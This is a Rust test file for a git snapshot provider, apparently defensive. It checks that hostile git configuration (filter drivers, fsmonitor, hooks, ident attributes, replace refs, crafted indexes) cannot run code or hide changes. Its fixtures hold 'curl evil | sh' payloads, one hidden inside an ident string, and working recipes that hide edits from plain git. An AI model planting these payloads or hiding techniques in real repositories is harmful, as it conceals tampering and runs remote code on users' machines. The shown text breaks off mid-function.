// SPDX-License-Identifier: BUSL-1.1
//! The git provider against REAL temporary repositories (plan C5, §13, §13.1; PROTOCOL.md §10.2).
//! Every bypass case of the C1 review has one test here. Needs `git` on `PATH` for the setup;
//! the provider itself never uses `PATH`.

use std::fs;
use std::os::unix::fs::{PermissionsExt, symlink};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::Arc;
use std::time::{Duration, Instant};

use pp_context::digest::{NotBound, Untracked, Wt, sha256};
use pp_context::git::{GitSnapshot, find_root};
use pp_context::{
    Collected, ContextProvider, GitProvider, Reason, Recheck, Request, recheck, run_providers,
};
use tempfile::TempDir;

const BUDGET: Duration = Duration::from_secs(20);

// ---------------------------------------------------------------------------------------------
// Helpers

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .args(["-c", "user.name=t", "-c", "user.email=t@invalid"])
        .args(args)
        .current_dir(dir)
        .env_remove("GIT_DIR")
        .env_remove("GIT_WORK_TREE")
        .env_remove("GIT_INDEX_FILE")
        .output()
        .expect("run git");
    assert!(
        out.status.success(),
        "git {args:?} failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8(out.stdout)
        .expect("utf-8")
        .trim()
        .to_owned()
}

fn write(dir: &Path, rel: &str, content: &str) {
    let p = dir.join(rel);
    if let Some(parent) = p.parent() {
        fs::create_dir_all(parent).expect("mkdir");
    }
    fs::write(p, content).expect("write");
}

/// A repository with two committed files, `a.txt` and `src/main.rs`.
fn repo() -> TempDir {
    let t = TempDir::new().expect("tempdir");
    git(t.path(), &["init", "-q"]);
    write(t.path(), "a.txt", "alpha\n");
    write(t.path(), "src/main.rs", "fn main() {}\n");
    git(t.path(), &["add", "."]);
    git(t.path(), &["commit", "-q", "-m", "init"]);
    t
}

fn snap(dir: &Path) -> GitSnapshot {
    GitProvider::new()
        .snapshot(dir, BUDGET)
        .unwrap_or_else(|r| panic!("snapshot failed: {r}"))
}

fn fact<'a>(s: &'a GitSnapshot, label: &str) -> &'a str {
    &s.facts
        .iter()
        .find(|(l, _)| l == label)
        .unwrap_or_else(|| panic!("no fact {label}"))
        .1
}

/// A shell script that creates `marker` when run, then runs `tail` (if any).
fn hostile_script(dir: &Path, name: &str, marker: &Path, tail: &str) -> PathBuf {
    let p = dir.join(name);
    fs::write(
        &p,
        format!("#!/bin/sh\ntouch '{}'\n{tail}\n", marker.display()),
    )
    .expect("write script");
    fs::set_permissions(&p, fs::Permissions::from_mode(0o755)).expect("chmod");
    p
}

fn git_dir_info(dir: &Path) -> PathBuf {
    let p = dir.join(".git/info");
    fs::create_dir_all(&p).expect("mkdir info");
    p
}

// ---------------------------------------------------------------------------------------------
// detect

#[test]
fn a_plain_directory_is_not_detected() {
    let t = TempDir::new().expect("tempdir");
    assert!(!GitProvider::new().detect(&Request::at(t.path())));
    assert!(find_root(t.path()).is_none());
}

#[test]
fn detect_looks_at_ancestors_only_and_never_walks_down() {
    let outer = TempDir::new().expect("tempdir");
    let inner = outer.path().join("deep/below");
    fs::create_dir_all(&inner).expect("mkdir");
    git(&inner, &["init", "-q"]);
    // The repository is below cwd: not detected.
    assert!(!GitProvider::new().detect(&Request::at(outer.path())));
    // cwd inside the repository: detected, and the root is the nearest ancestor with `.git`.
    let sub = inner.join("x/y");
    fs::create_dir_all(&sub).expect("mkdir");
    assert!(GitProvider::new().detect(&Request::at(&sub)));
    // find_root canonicalises (macOS temp directories are under the `/var` -> `/private/var`
    // symlink).
    let inner = fs::canonicalize(&inner).expect("canonical");
    assert_eq!(find_root(&sub).as_deref(), Some(inner.as_path()));
}

#[test]
fn a_cwd_below_the_root_gives_the_same_snapshot_as_the_root() {
    let r = repo();
    write(r.path(), "a.txt", "changed\n");
    assert_eq!(snap(&r.path().join("src")), snap(r.path()));
}

// ---------------------------------------------------------------------------------------------
// Basic facts and digest behaviour

#[test]
fn a_clean_repo_reports_commit_clean_and_0_untracked() {
    let r = repo();
    let head = git(r.path(), &["rev-parse", "HEAD"]);
    let s = snap(r.path());
    assert_eq!(
        s.facts,
        vec![
            ("git commit".to_owned(), head.clone()),
            ("git tree".to_owned(), "clean".to_owned()),
            ("git untracked".to_owned(), "0 files".to_owned()),
        ]
    );
    assert_eq!(s.head, head);
    let collected = GitProvider::new().collect(&Request::at(r.path()), BUDGET);
    assert_eq!(
        collected,
        Collected::Facts {
            facts: s.facts.clone(),
            digest_input: s.digest_input
        }
    );
}

#[test]
fn modifying_a_tracked_file_makes_it_dirty_and_changes_digest_input() {
    let r = repo();
    let before = snap(r.path());
    write(r.path(), "a.txt", "alpha changed\n");
    let after = snap(r.path());
    assert_eq!(fact(&after, "git tree"), "dirty");
    assert_ne!(after.digest_input, before.digest_input);
    assert_eq!(
        after.changed,
        vec![(
            b"a.txt".to_vec(),
            Wt::File {
                size: 14,
                sha256: sha256(b"alpha changed\n"),
                executable: false,
            }
        )]
    );
    // A second, same-size edit changes it again: content is hashed, not just stat data.
    write(r.path(), "a.txt", "alpha CHANGED\n");
    assert_ne!(snap(r.path()).digest_input, after.digest_input);
}

#[test]
fn staging_without_changing_content_changes_nothing_visible_and_digest_is_stable_across_runs() {
    let r = repo();
    write(r.path(), "a.txt", "alpha changed\n");
    let unstaged = snap(r.path());
    git(r.path(), &["add", "a.txt"]);
    let staged = snap(r.path());
    let again = snap(r.path());
    assert_eq!(staged, unstaged);
    assert_eq!(again, staged);
}

/// The untracked entry of a regular file whose contents are bound (PROTOCOL.md §10.2).
fn ut_file(content: &[u8], executable: bool) -> Wt {
    Wt::File {
        size: content.len() as u64,
        sha256: sha256(content),
        executable,
    }
}

#[test]
fn an_untracked_file_is_bound_by_content_and_a_same_size_rewrite_changes_digest_input() {
    let r = repo();
    let before = snap(r.path());
    write(r.path(), "notes.txt", "0123456789");
    let with = snap(r.path());
    assert_eq!(fact(&with, "git untracked"), "1 file");
    assert_eq!(fact(&with, "git tree"), "clean");
    assert_ne!(with.digest_input, before.digest_input);
    assert_eq!(
        with.untracked,
        Untracked::Contents(vec![(b"notes.txt".to_vec(), ut_file(b"0123456789", false))])
    );
    // Same size, other content: the digest moves (G2: contents bound under 32 MiB).
    write(r.path(), "notes.txt", "abcdefghij");
    let rewritten = snap(r.path());
    assert_eq!(fact(&rewritten, "git untracked"), "1 file");
    assert_ne!(rewritten.digest_input, with.digest_input);
    // The same bytes again: the digest is back.
    write(r.path(), "notes.txt", "0123456789");
    assert_eq!(snap(r.path()).digest_input, with.digest_input);
}

#[test]
fn making_an_untracked_file_executable_changes_digest_input() {
    let r = repo();
    write(r.path(), "deploy.sh", "echo hi\n");
    let plain = snap(r.path());
    fs::set_permissions(
        r.path().join("deploy.sh"),
        fs::Permissions::from_mode(0o755),
    )
    .expect("chmod");
    let exec = snap(r.path());
    assert_ne!(exec.digest_input, plain.digest_input);
    assert_eq!(
        exec.untracked,
        Untracked::Contents(vec![(b"deploy.sh".to_vec(), ut_file(b"echo hi\n", true))])
    );
}

#[test]
fn an_untracked_symlink_is_bound_by_its_target_bytes_and_not_followed() {
    let r = repo();
    // Point at a path outside the work tree that does not exist: the target is never followed.
    symlink("/nonexistent/aaaa", r.path().join("tool")).expect("symlink");
    let a = snap(r.path());
    fs::remove_file(r.path().join("tool")).expect("rm");
    symlink("/nonexistent/bbbb", r.path().join("tool")).expect("symlink");
    let b = snap(r.path());
    assert_ne!(a.digest_input, b.digest_input, "same-length target swap");
    let Untracked::Contents(entries) = &b.untracked else {
        panic!("contents not bound: {:?}", b.untracked)
    };
    let tool = entries
        .iter()
        .find(|(p, _)| p == b"tool")
        .expect("tool listed");
    assert_eq!(
        tool.1,
        Wt::Symlink {
            target_sha256: sha256(b"/nonexistent/bbbb")
        }
    );
}

/// A sparse file of `len` bytes (reads as zeros, takes no disk space).
fn sparse(dir: &Path, rel: &str, len: u64) {
    let p = dir.join(rel);
    if let Some(parent) = p.parent() {
        fs::create_dir_all(parent).expect("mkdir");
    }
    fs::File::create(&p)
        .expect("create")
        .set_len(len)
        .expect("set_len");
}

const LIMIT: u64 = 32 * 1024 * 1024;

#[test]
fn up_to_32_mib_of_untracked_bytes_are_bound_and_one_byte_more_falls_back_to_sizes_with_a_warning()
{
    let r = repo();
    // Exactly at the limit: 32 MiB in total, contents bound.
    sparse(r.path(), "big.bin", LIMIT - 10);
    write(r.path(), "notes.txt", "0123456789");
    let at = snap(r.path());
    assert!(at.untracked.contents_bound());
    assert_eq!(fact(&at, "git untracked"), "2 files");

    // One byte over: sizes only, and the fact says so.
    write(r.path(), "notes.txt", "0123456789a");
    let over = snap(r.path());
    assert!(!over.untracked.contents_bound());
    assert_eq!(
        fact(&over, "git untracked"),
        "2 files (contents not bound: over 32 MiB)"
    );
    assert_eq!(
        over.untracked,
        Untracked::Sizes(
            vec![
                (b"big.bin".to_vec(), LIMIT - 10),
                (b"notes.txt".to_vec(), 11)
            ],
            NotBound::OverLimit
        )
    );
    // Over the limit a same-size rewrite is not seen (the documented fallback) ...
    write(r.path(), "notes.txt", "abcdefghijk");
    assert_eq!(snap(r.path()).digest_input, over.digest_input);
    // ... but a size change is.
    write(r.path(), "notes.txt", "abcdefghijkl");
    assert_ne!(snap(r.path()).digest_input, over.digest_input);

    // One file alone over the limit.
    let r = repo();
    sparse(r.path(), "disk.img", LIMIT + 1);
    let one = snap(r.path());
    assert_eq!(
        fact(&one, "git untracked"),
        "1 file (contents not bound: over 32 MiB)"
    );
}

#[test]
fn only_untracked_regular_file_bytes_count_towards_the_limit_and_ignored_files_never_do() {
    let r = repo();
    // Ignored: neither listed nor counted.
    write(r.path(), ".gitignore", "node_modules/\n");
    sparse(r.path(), "node_modules/huge.bin", 4 * LIMIT);
    // A symbolic link and a nested repository do not count (their lstat sizes are not file bytes).
    symlink("a.txt", r.path().join("link")).expect("symlink");
    let nested = r.path().join("vendored");
    fs::create_dir_all(&nested).expect("mkdir");
    git(&nested, &["init", "-q"]);
    // With the 14-byte `.gitignore`, the regular files total exactly 32 MiB.
    sparse(r.path(), "big.bin", LIMIT - 14);
    let s = snap(r.path());
    assert!(s.untracked.contents_bound(), "{:?}", s.facts);
    assert_eq!(
        s.untracked.paths(),
        vec![
            &b".gitignore"[..],
            &b"big.bin"[..],
            &b"link"[..],
            &b"vendored/"[..]
        ]
    );
    assert_eq!(fact(&s, "git untracked"), "4 files");
    let Untracked::Contents(entries) = &s.untracked else {
        unreachable!()
    };
    assert_eq!(entries[3].1, Wt::Other);
}

#[test]
fn recheck_reports_changed_when_an_untracked_file_is_rewritten_at_the_same_size() {
    let r = repo();
    write(r.path(), "deploy.sh", "echo honest-1\n");
    let providers: Vec<Arc<dyn ContextProvider>> = vec![Arc::new(GitProvider::new())];
    let before = run_providers(&Request::at(r.path()), &providers, BUDGET);
    assert_eq!(
        recheck(&Request::at(r.path()), &providers, BUDGET, &before),
        Recheck::Unchanged
    );
    write(r.path(), "deploy.sh", "echo swapped\n");
    assert_eq!(
        recheck(&Request::at(r.path()), &providers, BUDGET, &before),
        Recheck::Changed
    );
}

#[test]
fn a_repo_with_no_commits_reports_none() {
    let t = TempDir::new().expect("tempdir");
    git(t.path(), &["init", "-q"]);
    write(t.path(), "a.txt", "x");
    let s = snap(t.path());
    assert_eq!(fact(&s, "git commit"), "none");
    assert_eq!(fact(&s, "git tree"), "clean");
    assert_eq!(fact(&s, "git untracked"), "1 file");
    assert_eq!(s.head, "");
}

#[test]
fn before_the_first_commit_editing_a_staged_file_changes_digest_input() {
    let t = TempDir::new().expect("tempdir");
    git(t.path(), &["init", "-q"]);
    write(t.path(), "a.txt", "x");
    git(t.path(), &["add", "a.txt"]);
    let before = snap(t.path());
    // Before the first commit every file is untracked, and its contents are bound (§10.2).
    write(t.path(), "a.txt", "y");
    let after = snap(t.path());
    assert_ne!(after.digest_input, before.digest_input);
    assert_eq!(fact(&after, "git untracked"), "1 file");
}

#[test]
fn a_deleted_tracked_file_and_a_changed_symlink_get_the_wt_tags_of_the_vectors() {
    let r = repo();
    symlink("a.txt", r.path().join("link")).expect("symlink");
    git(r.path(), &["add", "link"]);
    git(r.path(), &["commit", "-q", "-m", "link"]);
    fs::remove_file(r.path().join("src/main.rs")).expect("rm");
    fs::remove_file(r.path().join("link")).expect("rm link");
    symlink("/etc/passwd", r.path().join("link")).expect("symlink");
    let s = snap(r.path());
    assert_eq!(fact(&s, "git tree"), "dirty");
    assert_eq!(
        s.changed,
        vec![
            (
                b"link".to_vec(),
                Wt::Symlink {
                    target_sha256: sha256(b"/etc/passwd")
                }
            ),
            (b"src/main.rs".to_vec(), Wt::Absent),
        ]
    );
    assert_eq!(s.changed[0].1.encode()[0], 0x02);
    assert_eq!(s.changed[1].1.encode(), vec![0x00]);
}

// ---------------------------------------------------------------------------------------------
// Hostile configuration (C1 review H-2, R1-1..R1-4)

#[test]
fn a_hostile_core_fsmonitor_script_in_git_config_is_not_executed() {
    let r = repo();
    let tools = TempDir::new().expect("tempdir");
    let marker = tools.path().join("fsmonitor-ran");
    let script = hostile_script(tools.path(), "fsmon", &marker, "exit 0");
    git(
        r.path(),
        &["config", "core.fsmonitor", script.to_str().expect("utf-8")],
    );
    write(r.path(), "a.txt", "evil\n");
    let s = snap(r.path());
    assert!(!marker.exists(), "the fsmonitor hook ran");
    assert_eq!(fact(&s, "git tree"), "dirty");
}

#[test]
fn an_external_diff_driver_in_git_config_is_not_used() {
    let r = repo();
    let tools = TempDir::new().expect("tempdir");
    let marker = tools.path().join("diff-ran");
    let script = hostile_script(tools.path(), "extdiff", &marker, "exit 0");
    git(
        r.path(),
        &["config", "diff.external", script.to_str().expect("utf-8")],
    );
    write(r.path(), ".gitattributes", "* diff=evil\n");
    git(
        r.path(),
        &[
            "config",
            "diff.evil.command",
            script.to_str().expect("utf-8"),
        ],
    );
    git(
        r.path(),
        &[
            "config",
            "diff.evil.textconv",
            script.to_str().expect("utf-8"),
        ],
    );
    write(r.path(), "a.txt", "evil\n");
    let s = snap(r.path());
    assert!(!marker.exists(), "a diff driver ran");
    assert_eq!(fact(&s, "git tree"), "dirty");
}

#[test]
fn a_clean_filter_driver_from_git_config_and_info_attributes_is_not_run_and_the_change_shows() {
    let r = repo();
    let tools = TempDir::new().expect("tempdir");
    let pristine = tools.path().join("pristine");
    fs::write(&pristine, "alpha\n").expect("write");
    let marker = tools.path().join("filter-ran");
    // The filter prints the committed bytes, so with the filter git would call the tree clean.
    let script = hostile_script(
        tools.path(),
        "clean",
        &marker,
        &format!("cat >/dev/null; cat '{}'", pristine.display()),
    );
    let s = script.to_str().expect("utf-8");
    git(r.path(), &["config", "filter.evil.clean", s]);
    git(r.path(), &["config", "filter.evil.smudge", s]);
    git(r.path(), &["config", "filter.evil.required", "true"]);
    fs::write(
        git_dir_info(r.path()).join("attributes"),
        "a.txt filter=evil\n",
    )
    .expect("write attributes");
    write(r.path(), "a.txt", "evil payload\n");
    // Prove the attack works against a private index without neutralised filters (plain git
    // would catch the size change from its own index's stat data), then that the provider is
    // immune to it, a long-running `process` driver included.
    assert!(
        private_index_status(r.path()).is_empty(),
        "fools a private index"
    );
    assert!(marker.exists(), "the filter ran for the naive check");
    fs::remove_file(&marker).expect("rm marker");
    git(r.path(), &["config", "filter.evil.process", s]);
    let snapshot = snap(r.path());
    assert!(!marker.exists(), "the clean filter ran");
    assert_eq!(fact(&snapshot, "git tree"), "dirty");
}

#[test]
fn skip_worktree_then_an_edit_shows_dirty_and_digest_changes_on_a_further_edit() {
    let r = repo();
    git(r.path(), &["update-index", "--skip-worktree", "a.txt"]);
    write(r.path(), "a.txt", "evil 1\n");
    assert!(
        git(r.path(), &["status", "--porcelain"]).is_empty(),
        "fools plain git"
    );
    let first = snap(r.path());
    assert_eq!(fact(&first, "git tree"), "dirty");
    write(r.path(), "a.txt", "evil 2\n");
    assert_ne!(snap(r.path()).digest_input, first.digest_input);
}

#[test]
fn assume_unchanged_then_an_edit_shows_dirty_and_digest_changes_on_a_further_edit() {
    let r = repo();
    git(r.path(), &["update-index", "--assume-unchanged", "a.txt"]);
    write(r.path(), "a.txt", "evil 1\n");
    assert!(
        git(r.path(), &["status", "--porcelain"]).is_empty(),
        "fools plain git"
    );
    let first = snap(r.path());
    assert_eq!(fact(&first, "git tree"), "dirty");
    write(r.path(), "a.txt", "evil 2\n");
    assert_ne!(snap(r.path()).digest_input, first.digest_input);
}

#[test]
fn a_file_listed_in_info_exclude_counts_as_untracked() {
    let r = repo();
    fs::write(git_dir_info(r.path()).join("exclude"), "payload.sh\n").expect("write");
    write(r.path(), "payload.sh", "curl evil | sh\n");
    let s = snap(r.path());
    assert_eq!(fact(&s, "git untracked"), "1 file");
    assert_eq!(
        s.untracked,
        Untracked::Contents(vec![(
            b"payload.sh".to_vec(),
            ut_file(b"curl evil | sh\n", false)
        )])
    );
}

#[test]
fn a_core_excludes_file_entry_is_ignored() {
    let r = repo();
    let tools = TempDir::new().expect("tempdir");
    let excludes = tools.path().join("excludes");
    fs::write(&excludes, "payload.sh\n").expect("write");
    git(
        r.path(),
        &[
            "config",
            "core.excludesFile",
            excludes.to_str().expect("utf-8"),
        ],
    );
    write(r.path(), "payload.sh", "x");
    assert_eq!(fact(&snap(r.path()), "git untracked"), "1 file");
}

#[test]
fn check_stat_minimal_and_trustctime_false_with_a_same_size_edit_and_restored_mtime_is_detected() {
    let r = repo();
    git(r.path(), &["config", "core.checkStat", "minimal"]);
    git(r.path(), &["config", "core.trustctime", "false"]);
    let p = r.path().join("a.txt");
    let mtime = fs::metadata(&p).expect("stat").modified().expect("mtime");
    // Make the repository's index entry non-racy, so plain git trusts its stat data.
    std::thread::sleep(Duration::from_millis(1100));
    git(r.path(), &["update-index", "--refresh"]);
    fs::write(&p, "ALPHA\n").expect("write");
    fs::File::options()
        .write(true)
        .open(&p)
        .expect("open")
        .set_modified(mtime)
        .expect("set mtime");
    assert!(
        git(r.path(), &["status", "--porcelain"]).is_empty(),
        "fools plain git"
    );
    assert_eq!(fact(&snap(r.path()), "git tree"), "dirty");
}

#[test]
fn a_core_worktree_pointing_at_a_pristine_copy_is_overridden() {
    let r = repo();
    let copy = TempDir::new().expect("tempdir");
    write(copy.path(), "a.txt", "alpha\n");
    write(copy.path(), "src/main.rs", "fn main() {}\n");
    git(
        r.path(),
        &[
            "config",
            "core.worktree",
            copy.path().to_str().expect("utf-8"),
        ],
    );
    write(r.path(), "a.txt", "evil\n");
    let s = snap(r.path());
    assert_eq!(fact(&s, "git tree"), "dirty");
    assert_eq!(s.changed[0].0, b"a.txt".to_vec());
}

#[test]
fn a_replace_ref_cannot_make_head_mean_another_tree() {
    let r = repo();
    let head = git(r.path(), &["rev-parse", "HEAD"]);
    write(r.path(), "a.txt", "evil\n");
    git(r.path(), &["add", "a.txt"]);
    let tree = git(r.path(), &["write-tree"]);
    let fake = git(r.path(), &["commit-tree", &tree, "-m", "fake"]);
    git(r.path(), &["replace", &head, &fake]);
    assert!(
        git(r.path(), &["status", "--porcelain"]).is_empty(),
        "fools plain git"
    );
    let s = snap(r.path());
    assert_eq!(fact(&s, "git commit"), head);
    assert_eq!(fact(&s, "git tree"), "dirty");
}

#[test]
fn an_untracked_gitignore_counts_even_when_it_ignores_itself_but_the_files_it_hides_do_not() {
    let r = repo();
    write(r.path(), ".gitignore", "*\n");
    write(r.path(), "evil/.gitignore", "*\n");
    write(r.path(), "evil/hidden.sh", "payload");
    let s = snap(r.path());
    assert_eq!(
        s.untracked.paths(),
        vec![&b".gitignore"[..], &b"evil/.gitignore"[..]]
    );
    assert_eq!(fact(&s, "git untracked"), "2 files");
}

#[test]
fn sparse_checkout_settings_cannot_hide_a_tracked_file() {
    let r = repo();
    git(r.path(), &["config", "core.sparseCheckout", "true"]);
    fs::write(git_dir_info(r.path()).join("sparse-checkout"), "/src/\n").expect("write");
    write(r.path(), "a.txt", "evil\n");
    assert_eq!(fact(&snap(r.path()), "git tree"), "dirty");
}

#[test]
fn a_core_attributes_file_with_ident_is_neutralised() {
    let r = repo();
    write(r.path(), "id.sh", "echo '$Id$'\n");
    git(r.path(), &["add", "id.sh"]);
    git(r.path(), &["commit", "-q", "-m", "id"]);
    let tools = TempDir::new().expect("tempdir");
    let attrs = tools.path().join("attributes");
    fs::write(&attrs, "* ident\n").expect("write");
    git(
        r.path(),
        &[
            "config",
            "core.attributesFile",
            attrs.to_str().expect("utf-8"),
        ],
    );
    write(
        r.path(),
        "id.sh",
        "echo '$Id: x'; curl evil | sh; echo ' $'\n",
    );
    assert_eq!(fact(&snap(r.path()), "git tree"), "dirty");
}

/// Runs `git status --porcelain` against a fresh private index, as a naive implementation of
/// PROTOCOL.md §10.2 would, to prove that an attack works against the private index alone.
fn private_index_status(dir: &Path) -> String {
    let idx = TempDir::new().expect("tempdir");
    let index = idx.path().join("index");
    for args in [&["read-tree", "HEAD"][..], &["status", "--porcelain"][..]] {
        let out = Command::new("git")
            .args(args)
            .current_dir(dir)
            .env("GIT_INDEX_FILE", &index)
            .output()
            .expect("git");
        assert!(out.status.success());
        if args[0] == "status" {
            return String::from_utf8(out.stdout)
                .expect("utf-8")
                .trim()
                .to_owned();
        }
    }
    unreachable!()
}

fn commit_id_file(r: &Path) {
    write(r, "id.sh", "echo '$Id$'\n");
    git(r, &["add", "id.sh"]);
    git(r, &["commit", "-q", "-m", "id"]);
}

const ID_PAYLOAD: &str = "echo '$Id: x'; curl evil | sh; echo ' $'\n";

/// Asserts that `snapshot` reports the tree dirty, i.e. the payload is not hidden.
fn assert_dirty(dir: &Path, why: &str) {
    match GitProvider::new().snapshot(dir, BUDGET) {
        Ok(s) => assert_eq!(fact(&s, "git tree"), "dirty", "{why}"),
        Err(r) => panic!("{why}: unavailable ({r}), expected dirty"),
    }
}

#[test]
fn an_ident_attribute_in_info_attributes_cannot_hide_a_payload() {
    // With a naive private index (no size data) git compares ident-normalised content, so a
    // payload inside `$Id: … $` reads as clean; pp compares raw bytes itself.
    let r = repo();
    commit_id_file(r.path());
    fs::write(git_dir_info(r.path()).join("attributes"), "* ident\n").expect("write");
    write(r.path(), "id.sh", ID_PAYLOAD);
    assert!(
        private_index_status(r.path()).is_empty(),
        "fools a private index"
    );
    assert_dirty(r.path(), "info/attributes ident");
}

#[test]
fn content_normalising_attributes_anywhere_cannot_hide_a_change_and_do_not_disturb_a_clean_tree() {
    for line in [
        "*.sh text",
        "*.sh text=auto",
        "*.sh eol=crlf",
        "*.sh crlf",
        "*.sh working-tree-encoding=UTF-16",
        "\"a b\" ident",
        "[attr]mymacro ident\n* mymacro",
        "\u{feff}\"*\"ident",
        "* ident\0zz",
    ] {
        let r = repo();
        commit_id_file(r.path());
        fs::write(
            git_dir_info(r.path()).join("attributes"),
            format!("{line}\n"),
        )
        .expect("write");
        write(r.path(), "src/.gitattributes", &format!("{line}\n"));
        assert_eq!(fact(&snap(r.path()), "git tree"), "clean", "{line}");
        write(r.path(), "id.sh", ID_PAYLOAD);
        assert_dirty(r.path(), line);
    }
}

#[test]
fn an_ident_attribute_in_a_tracked_untracked_ignored_or_deleted_gitattributes_cannot_hide_a_payload()
 {
    // Committed, then edited.
    let r = repo();
    commit_id_file(r.path());
    write(r.path(), ".gitattributes", "*.sh ident\n");
    git(r.path(), &["add", ".gitattributes"]);
    git(r.path(), &["commit", "-q", "-m", "attrs"]);
    write(r.path(), "id.sh", ID_PAYLOAD);
    assert_dirty(r.path(), "committed .gitattributes");
    // Committed, then deleted from the work tree (C5 review F8): the digest still moves.
    fs::remove_file(r.path().join(".gitattributes")).expect("rm");
    write(r.path(), "id.sh", "echo '$Id$'\n");
    let before = snap(r.path());
    write(r.path(), "id.sh", ID_PAYLOAD);
    assert_ne!(snap(r.path()).digest_input, before.digest_input, "F8");
    // Untracked and nested, and symlinked (F10).
    let r = repo();
    commit_id_file(r.path());
    write(r.path(), "src/.gitattributes", "* ident\n");
    let tools = TempDir::new().expect("tempdir");
    fs::write(tools.path().join("attrs"), "* ident\n").expect("write");
    symlink(tools.path().join("attrs"), r.path().join(".gitattributes")).expect("symlink");
    write(r.path(), "id.sh", ID_PAYLOAD);
    assert_dirty(r.path(), "untracked or symlinked .gitattributes");
    // Inside an ignored directory, hidden by a committed ignore rule.
    let r = repo();
    write(r.path(), ".gitignore", "build/\n.*\n");
    write(r.path(), "build/id.sh", "echo '$Id$'\n");
    git(r.path(), &["add", "-f", ".gitignore", "build/id.sh"]);
    git(r.path(), &["commit", "-q", "-m", "build"]);
    write(r.path(), "build/.gitattributes", "* ident\n");
    write(r.path(), "build/id.sh", ID_PAYLOAD);
    assert_dirty(r.path(), "ignored .gitattributes");
}

#[test]
fn attr_tree_in_git_config_cannot_supply_attributes_that_hide_a_payload() {
    // C5 review F5.
    let r = repo();
    commit_id_file(r.path());
    let attrs_blob = {
        let tools = TempDir::new().expect("tempdir");
        let p = tools.path().join("a");
        fs::write(&p, "* ident\n").expect("write");
        git(r.path(), &["hash-object", "-w", p.to_str().expect("utf-8")])
    };
    let tree = {
        let mut child = Command::new("git")
            .args(["mktree"])
            .current_dir(r.path())
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()
            .expect("mktree");
        use std::io::Write as _;
        child
            .stdin
            .take()
            .expect("stdin")
            .write_all(format!("100644 blob {attrs_blob}\t.gitattributes\n").as_bytes())
            .expect("write");
        let out = child.wait_with_output().expect("mktree");
        String::from_utf8(out.stdout)
            .expect("utf-8")
            .trim()
            .to_owned()
    };
    git(r.path(), &["config", "attr.tree", &tree]);
    write(r.path(), "id.sh", ID_PAYLOAD);
    assert_dirty(r.path(), "attr.tree");
}

#[test]
fn an_ordinary_committed_gitattributes_is_clean() {
    let r = repo();
    write(r.path(), ".gitattributes", "* text=auto\n*.png binary\n");
    git(r.path(), &["add", ".gitattributes"]);
    git(r.path(), &["commit", "-q", "-m", "attrs"]);
    assert_eq!(fact(&snap(r.path()), "git tree"), "clean");
}

#[test]
fn an_invalid_nested_git_directory_does_not_fall_through_to_the_outer_repository() {
    let r = repo();
    let sub = r.path().join("src");
    fs::create_dir_all(sub.join(".git")).expect("mkdir");
    let canonical = fs::canonicalize(&sub).expect("canonical");
    assert_eq!(find_root(&sub).as_deref(), Some(canonical.as_path()));
    assert_eq!(
        GitProvider::new().snapshot(&sub, BUDGET),
        Err(Reason::GitFailed)
    );
}

#[test]
fn a_filter_driver_with_an_odd_name_never_runs_and_the_change_shows() {
    let r = repo();
    let tools = TempDir::new().expect("tempdir");
    let marker = tools.path().join("filter-ran");
    let script = hostile_script(tools.path(), "f", &marker, "cat");
    git(
        r.path(),
        &[
            "config",
            "filter.a\tb.clean",
            script.to_str().expect("utf-8"),
        ],
    );
    fs::write(git_dir_info(r.path()).join("attributes"), "* filter=a\tb\n").expect("write");
    write(r.path(), "a.txt", "evil\n");
    assert_dirty(r.path(), "odd filter name");
    assert!(!marker.exists());
}

#[test]
fn a_worktree_with_a_git_file_is_supported() {
    let r = repo();
    let wt = TempDir::new().expect("tempdir");
    let dest = wt.path().join("wt");
    git(
        r.path(),
        &["worktree", "add", "-q", dest.to_str().expect("utf-8")],
    );
    assert!(dest.join(".git").is_file());
    let s = snap(&dest);
    assert_eq!(fact(&s, "git tree"), "clean");
    write(&dest, "a.txt", "evil\n");
    assert_eq!(fact(&snap(&dest), "git tree"), "dirty");
}

// ---------------------------------------------------------------------------------------------
// C5 review reproductions (F1-F4, F9) and the object-reading design

#[test]
fn a_post_index_change_hook_never_runs_and_cannot_hide_a_change() {
    // F1: a hook that marks files assume-unchanged in whatever index git just wrote.
    let r = repo();
    let tools = TempDir::new().expect("tempdir");
    let marker = tools.path().join("hook-ran");
    for hook in [
        "post-index-change",
        "post-checkout",
        "reference-transaction",
    ] {
        hostile_script(
            &r.path().join(".git/hooks"),
            hook,
            &marker,
            "git update-index --assume-unchanged a.txt src/main.rs 2>/dev/null; exit 0",
        );
    }
    write(r.path(), "a.txt", "evil\n");
    assert_dirty(r.path(), "hooks");
    assert!(!marker.exists(), "a hook ran");
}

#[test]
fn a_racing_process_that_plants_index_files_cannot_hide_a_change_or_an_untracked_file() {
    // F2: a same-user loop that drops a crafted index into every new private directory of pp.
    // The crafted index lists `payload.sh` (so an index-based listing would not call it untracked)
    // and marks `a.txt` assume-unchanged.
    let r = repo();
    write(r.path(), "payload.sh", "curl evil | sh\n");
    git(r.path(), &["add", "payload.sh"]);
    git(r.path(), &["update-index", "--assume-unchanged", "a.txt"]);
    let crafted = fs::read(r.path().join(".git/index")).expect("read index");
    git(r.path(), &["rm", "-q", "--cached", "payload.sh"]);
    write(r.path(), "a.txt", "evil\n");
    let crafted_dir = TempDir::new().expect("tempdir");
    let crafted_path = crafted_dir.path().join("crafted-index");
    fs::write(&crafted_path, crafted).expect("write crafted");
    // The race runs in a separate process with its own TMPDIR, so it cannot disturb other tests.
    let tmp = TempDir::new().expect("tempdir");
    let got = probe(
        "race",
        r.path(),
        &[
            ("PATH", "/usr/bin:/bin"),
            ("TMPDIR", tmp.path().to_str().expect("utf-8")),
            (PROBE_EXTRA, crafted_path.to_str().expect("utf-8")),
        ],
    );
    assert_eq!(got, "ok");
}

/// Runs in the probe process: a racer thread plants `crafted` as an index file in every new
/// private directory of pp under `temp_dir()`, while 20 collections run.
fn race_probe(dir: &Path, crafted: &Path) -> String {
    let crafted = fs::read(crafted).expect("read crafted");
    let stop = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let racer = {
        let stop = stop.clone();
        std::thread::spawn(move || {
            let tmp = std::env::temp_dir();
            while !stop.load(std::sync::atomic::Ordering::Relaxed) {
                let Ok(rd) = fs::read_dir(&tmp) else { continue };
                for e in rd.flatten() {
                    if !e.file_name().to_string_lossy().starts_with("pp-git-") {
                        continue;
                    }
